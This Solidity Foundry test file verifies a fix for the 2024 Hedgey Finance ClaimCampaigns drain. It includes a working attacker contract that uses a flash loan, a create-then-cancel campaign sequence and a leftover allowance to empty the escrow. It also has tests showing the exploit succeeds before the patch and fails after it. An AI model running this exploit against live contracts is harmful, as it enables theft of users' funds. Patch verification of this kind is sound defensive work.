// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the Hedgey Finance ClaimCampaigns drain (April 2024).
//
// The fix (patch/fix.diff, Hedgey's own commit de28fd4): createLockedCampaign() no longer
// calls safeIncreaseAllowance(token, claimLockup.tokenLocker, campaign.amount); claimTokens()
// approves c.tokenLocker for exactly claimAmount right before the locker's createPlan() pulls
// it. The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, built by crypto-training's
// scripts/build-poc-patch.mjs; it is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-04-HedgeyFinance_exp --match-path test/HedgeyFinance_patch.sol -vv

enum PTokenLockup {
    Unlocked,
    Locked,
    Vesting
}

struct PCampaign {
    address manager;
    address token;
    uint256 amount;
    uint256 end;
    PTokenLockup tokenLockup;
    bytes32 root;
}

struct PDonation {
    address tokenLocker;
    uint256 amount;
    uint256 rate;
    uint256 start;
    uint256 cliff;
    uint256 period;
}

struct PClaimLockup {
    address tokenLocker;
    uint256 start;
    uint256 cliff;
    uint256 period;
    uint256 periods;
}

interface IClaimCampaignsP {
    function createLockedCampaign(
        bytes16 id,
        PCampaign memory campaign,
        PClaimLockup memory claimLockup,
        PDonation memory donation
    ) external;
    function cancelCampaign(bytes16 campaignId) external;
    function claimTokens(bytes16 campaignId, bytes32[] memory proof, uint256 claimAmount) external;
}

IClaimCampaignsP constant HEDGEY = IClaimCampaignsP(0xBc452fdC8F851d7c5B72e1Fe74DFB63bb793D511);
IBalancerVault constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IERC20 constant USDC_P = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);

/// The DeFiHackLabs attack from test/HedgeyFinance_exp.sol (inline in the test there), moved
/// into its own contract so it can run against both versions. Same calls, same numbers.
contract HedgeyAttacker {
    uint256 private constant LOAN = 1_305_000 * 1e6;

    function attack() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(USDC_P);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = LOAN;
        BALANCER.flashLoan(address(this), tokens, amounts, "");

        // the dangling allowance left by createLockedCampaign + cancelCampaign
        uint256 escrowBalance = USDC_P.balanceOf(address(HEDGEY));
        USDC_P.transferFrom(address(HEDGEY), msg.sender, escrowBalance);
    }

    function receiveFlashLoan(address[] memory, uint256[] memory, uint256[] memory, bytes memory) external payable {
        USDC_P.approve(address(HEDGEY), LOAN);
        bytes16 campaignId = 0x00000000000000000000000000000001;

        PCampaign memory campaign;
        campaign.manager = address(this);
        campaign.token = address(USDC_P);
        campaign.amount = LOAN;
        campaign.end = 3_133_666_800;
        campaign.tokenLockup = PTokenLockup.Locked;
        campaign.root = "";

        PClaimLockup memory claimLockup;
        claimLockup.tokenLocker = address(this);

        PDonation memory donation;
        donation.tokenLocker = address(this);

        HEDGEY.createLockedCampaign(campaignId, campaign, claimLockup, donation);
        HEDGEY.cancelCampaign(campaignId);
        USDC_P.transfer(address(BALANCER), LOAN);
    }
}

/// Stand-in for Hedgey's TokenLockupPlans in the functionality test: createPlan() pulls the
/// claimed amount from ClaimCampaigns with transferFrom, as the real lockup contract does.
contract MockLockupPlans {
    address public lastRecipient;
    uint256 public lastAmount;

    function createPlan(address recipient, address token, uint256 amount, uint256, uint256, uint256, uint256)
        external
        returns (uint256)
    {
        IERC20(token).transferFrom(msg.sender, address(this), amount);
        lastRecipient = recipient;
        lastAmount = amount;
        return 1;
    }
}

contract HedgeyFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xbc452fdc8f851d7c5b72e1fe74dfb63bb793d511.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_687_890 - 1);
        vm.label(address(HEDGEY), "ClaimCampaigns");
        vm.label(address(USDC_P), "USDC");
        vm.label(address(BALANCER), "BalancerVault");
    }

    function _applyPatch() internal {
        vm.etch(address(HEDGEY), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched contract is drained (same attack, same fork block).
    function test_vulnerable_escrowDrained() public {
        uint256 escrowBefore = USDC_P.balanceOf(address(HEDGEY));
        HedgeyAttacker attacker = new HedgeyAttacker();
        attacker.attack();
        emit log_named_decimal_uint("vulnerable: escrow USDC before", escrowBefore, 6);
        emit log_named_decimal_uint("vulnerable: attacker profit USDC", USDC_P.balanceOf(address(this)), 6);
        assertEq(USDC_P.balanceOf(address(HEDGEY)), 0, "escrow drained");
        assertEq(USDC_P.balanceOf(address(this)), escrowBefore, "attacker took every other campaign's USDC");
    }

    /// The patched contract: the same attack reverts and the escrow keeps its USDC.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 escrowBefore = USDC_P.balanceOf(address(HEDGEY));
        uint256 balancerBefore = USDC_P.balanceOf(address(BALANCER));
        HedgeyAttacker attacker = new HedgeyAttacker();

        vm.expectRevert("ERC20: transfer amount exceeds allowance");
        attacker.attack();

        emit log_named_decimal_uint("patched: escrow USDC after", USDC_P.balanceOf(address(HEDGEY)), 6);
        assertEq(USDC_P.balanceOf(address(HEDGEY)), escrowBefore, "escrow keeps other campaigns' USDC");
        assertEq(USDC_P.balanceOf(address(this)), 0, "attacker gets nothing");
        assertEq(USDC_P.balanceOf(address(BALANCER)), balancerBefore, "flash loan unwound");
        assertEq(USDC_P.allowance(address(HEDGEY), address(attacker)), 0, "no allowance for the attacker");

        // Even without the final drain, create + cancel leaves no allowance behind.
        vm.prank(address(BALANCER));
        USDC_P.transfer(address(attacker), 1_305_000 * 1e6);
        address[] memory a;
        uint256[] memory b;
        attacker.receiveFlashLoan(a, b, b, "");
        assertEq(USDC_P.allowance(address(HEDGEY), address(attacker)), 0, "create + cancel grants nothing");
        assertEq(USDC_P.balanceOf(address(HEDGEY)), escrowBefore, "deposit fully refunded, escrow unchanged");
    }

    /// The patch keeps locked campaigns working: a claim approves the locker for exactly the
    /// claimed amount, the locker pulls it, and cancelling refunds only the unclaimed rest.
    function test_patched_lockedCampaignClaimAndCancel() public {
        _applyPatch();
        address manager = makeAddr("manager");
        address claimer = makeAddr("claimer");
        MockLockupPlans locker = new MockLockupPlans();
        uint256 amount = 1000e6;
        uint256 claimAmount = 400e6;

        vm.prank(address(BALANCER));
        USDC_P.transfer(manager, amount);
        uint256 escrowBefore = USDC_P.balanceOf(address(HEDGEY));

        // single-leaf merkle tree: root = leaf, empty proof
        bytes32 root = keccak256(bytes.concat(keccak256(abi.encode(claimer, claimAmount))));
        PCampaign memory campaign = PCampaign(manager, address(USDC_P), amount, block.timestamp + 30 days, PTokenLockup.Locked, root);
        PClaimLockup memory claimLockup = PClaimLockup(address(locker), 0, 0, 1 days, 10);
        PDonation memory donation;
        bytes16 id = bytes16(uint128(0xC0FFEE));

        vm.startPrank(manager);
        USDC_P.approve(address(HEDGEY), amount);
        HEDGEY.createLockedCampaign(id, campaign, claimLockup, donation);
        vm.stopPrank();
        assertEq(USDC_P.balanceOf(address(HEDGEY)), escrowBefore + amount, "deposit escrowed");
        assertEq(USDC_P.allowance(address(HEDGEY), address(locker)), 0, "no up-front allowance");

        vm.prank(claimer);
        HEDGEY.claimTokens(id, new bytes32[](0), claimAmount);
        assertEq(locker.lastRecipient(), claimer, "plan created for the claimer");
        assertEq(locker.lastAmount(), claimAmount, "plan holds the claimed amount");
        assertEq(USDC_P.balanceOf(address(locker)), claimAmount, "locker pulled exactly the claim");
        assertEq(USDC_P.allowance(address(HEDGEY), address(locker)), 0, "claim allowance fully used");

        vm.prank(manager);
        HEDGEY.cancelCampaign(id);
        assertEq(USDC_P.balanceOf(manager), amount - claimAmount, "manager refunded the unclaimed 600 USDC");
        assertEq(USDC_P.balanceOf(address(HEDGEY)), escrowBefore, "other campaigns' USDC untouched");
    }
}
